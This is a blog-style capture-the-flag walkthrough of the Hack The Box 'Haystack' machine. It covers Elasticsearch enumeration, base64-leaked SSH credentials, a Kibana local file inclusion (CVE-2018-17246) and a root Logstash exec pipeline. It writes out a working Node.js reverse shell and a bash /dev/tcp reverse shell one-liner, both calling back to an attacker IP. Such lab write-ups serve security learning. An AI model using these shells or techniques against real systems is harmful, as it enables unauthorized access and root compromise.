---
title: "Hackthebox Haystack Walkthrough"
description: "Hackthebox Haystack Walkthrough"
date: 2026-12-22 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Haystack,Walkthrough,Linux]
image :
    path : /assets/img/haystack/banner.png
---

- Haystack is a Linux Easy Level Machine . i search an exposed elasticsearch instance for a needle in the haystack , decode base64 quotes that leak ssh credentials , use a Kibana local file inclusion to get code execution as kibana , and then abuse a root logstash pipeline that executes any command dropped into a watched file .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan . port 9200 is elasticsearch 6.4.2 , which i queried directly for its indices .

```
┌──(kali㉿kali)-[~]
└─$ curl http://10.129.3.250:9200/_cat/indices?v
green  open   .kibana ...
yellow open   quotes  ...  253 docs
yellow open   bank    ...  1000 docs
```

- the quotes index is the haystack . searching through it i found two spanish quotes carrying base64 strings .

```
"quote": "Esta clave no se puede perder, la guardo aca: cGFzczogc3BhbmlzaC5pcy5rZXk="
"quote": "Tengo que guardar la clave para la maquina: dXNlcjogc2VjdXJpdHkg"
```

- decoding those gives `pass: spanish.is.key` and `user: security` .

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- those credentials logged in over ssh as security , giving me the user flag .

```
┌──(kali㉿kali)-[~]
└─$ ssh security@10.129.3.250
[security@haystack ~]$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- enumeration showed Kibana listening on localhost:5601 . that version is affected by a local file inclusion ( CVE-2018-17246 ) that lets you load a node module and get code execution as the kibana user . i dropped a node reverse shell and triggered it through the Timelion endpoint .

```
(function() {
    var net = require("net"), cp = require("child_process"), sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(1234, "10.10.16.93", function() {
        client.pipe(sh.stdin); sh.stdout.pipe(client); sh.stderr.pipe(client);
    });
    return /a/;
})();
```

- as kibana i had write access to /etc/logstash/conf.d , where the logstash pipeline runs as root . the input reads any file matching /opt/kibana/logstash_* , the filter greps for an Ejecutar comando line , and the output runs it through the exec plugin .

```
bash-4.2$ cat /etc/logstash/conf.d/input.conf
input { file { path => "/opt/kibana/logstash_*" ... type => "execute" } }
bash-4.2$ cat /etc/logstash/conf.d/filter.conf
filter { if [type] == "execute" { grok { match => { "message" => "Ejecutar\s*comando\s*:\s+%{GREEDYDATA:comando}" } } } }
```

- so i wrote a reverse shell into a logstash_ file and waited for the pipeline to pick it up and run it as root .

```
echo 'Ejecutar comando: bash -i >& /dev/tcp/10.10.16.93/3434 0>&1' > /opt/kibana/logstash_exec
```

```
[root@haystack /]# id
uid=0(root) gid=0(root)
[root@haystack /]# cat /root/root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
